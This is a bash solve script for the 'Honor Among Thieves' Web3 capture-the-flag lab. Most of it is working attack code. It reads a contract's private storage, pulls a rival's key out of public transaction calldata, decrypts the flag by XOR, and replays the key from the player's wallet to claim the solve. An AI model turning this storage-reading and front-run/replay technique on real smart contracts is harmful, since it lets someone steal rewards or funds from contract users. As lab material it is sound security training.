#!/usr/bin/env bash
# Solve the "Honor Among Thieves" Web3 lab.
#
# The rival group already solved the challenge on-chain. The blockchain is
# transparent, so the successful talk(bytes32) key is sitting in the calldata
# of the transaction that emitted Voice(5). We replay that key from our own
# wallet to become the solver, then ask /flag for the reward.
#
# Usage:
#   ./solve.sh
#   BASE_URL=http://<host>:<port> ./solve.sh
#
# Requirements: cast (Foundry), curl, jq, python3.
set -euo pipefail

BASE_URL="${BASE_URL:-http://154.57.164.70:34154}"
RPC="$BASE_URL/rpc"

info="$(curl -sS -f "$BASE_URL/connection_info")"
PK="$(jq -r .PrivateKey <<<"$info")"
PLAYER="$(jq -r .Address <<<"$info")"
SETUP="$(jq -r .setupAddress <<<"$info")"
TARGET="$(jq -r .TargetAddress <<<"$info")"

echo "[*] Endpoint : $BASE_URL"
echo "[*] Player   : $PLAYER"
echo "[*] Setup    : $SETUP"
echo "[*] Target   : $TARGET"

echo "[*] Reading private storage..."
ENC="$(cast storage "$TARGET" 0 --rpc-url "$RPC")"
HASH="$(cast storage "$TARGET" 1 --rpc-url "$RPC")"
echo "    encryptedFlag (slot 0) = $ENC"
echo "    hashedFlag    (slot 1) = $HASH"

echo "[*] Looking for the rival's successful Voice(5) event..."
LOGS="$(cast logs --address "$TARGET" --from-block 0 --to-block latest --rpc-url "$RPC" --json)"
TX="$(jq -r '.[] | select(.topics[1] | endswith("05")) | .transactionHash' <<<"$LOGS" | head -n1)"
if [ -z "$TX" ] || [ "$TX" = "null" ]; then
  echo "[!] No Voice(5) transaction found; cannot recover the rival's key." >&2
  exit 1
fi
echo "    rival solve tx = $TX"

echo "[*] Extracting the key from the public transaction calldata..."
INPUT="$(cast tx "$TX" input --rpc-url "$RPC")"
KEY="0x${INPUT:10}"
echo "    talk key = $KEY"

echo "[*] Recovering the plaintext (key XOR encryptedFlag)..."
FLAG_HEX="$(python3 - "$ENC" "$KEY" <<'PY'
import sys
enc = bytes.fromhex(sys.argv[1][2:])
key = bytes.fromhex(sys.argv[2][2:])
flag = bytes(a ^ b for a, b in zip(enc, key))
print(flag.hex())
PY
)"
FLAG="$(python3 - "$FLAG_HEX" <<'PY'
import sys
raw = bytes.fromhex(sys.argv[1])
print(raw.rstrip(b"\x00").decode())
PY
)"
echo "    recovered flag = $FLAG"
echo "    keccak(flag)   = $(cast keccak "0x$FLAG_HEX")"
echo "    expected hash  = $HASH"

echo "[*] Replaying the key from our wallet to become solver..."
cast send "$TARGET" 'talk(bytes32)' "$KEY" --rpc-url "$RPC" --private-key "$PK" >/dev/null
echo "    solver() = $(cast call "$TARGET" 'solver()(address)' --rpc-url "$RPC")"

SOLVED="$(cast call "$SETUP" 'isSolved(address)(bool)' "$PLAYER" --rpc-url "$RPC")"
echo "[*] isSolved($PLAYER) = $SOLVED"
if [ "$SOLVED" != "true" ]; then
  echo "[!] Challenge is not solved" >&2
  exit 1
fi

echo "[*] Fetching flag..."
curl -sS -f "$BASE_URL/flag"
echo
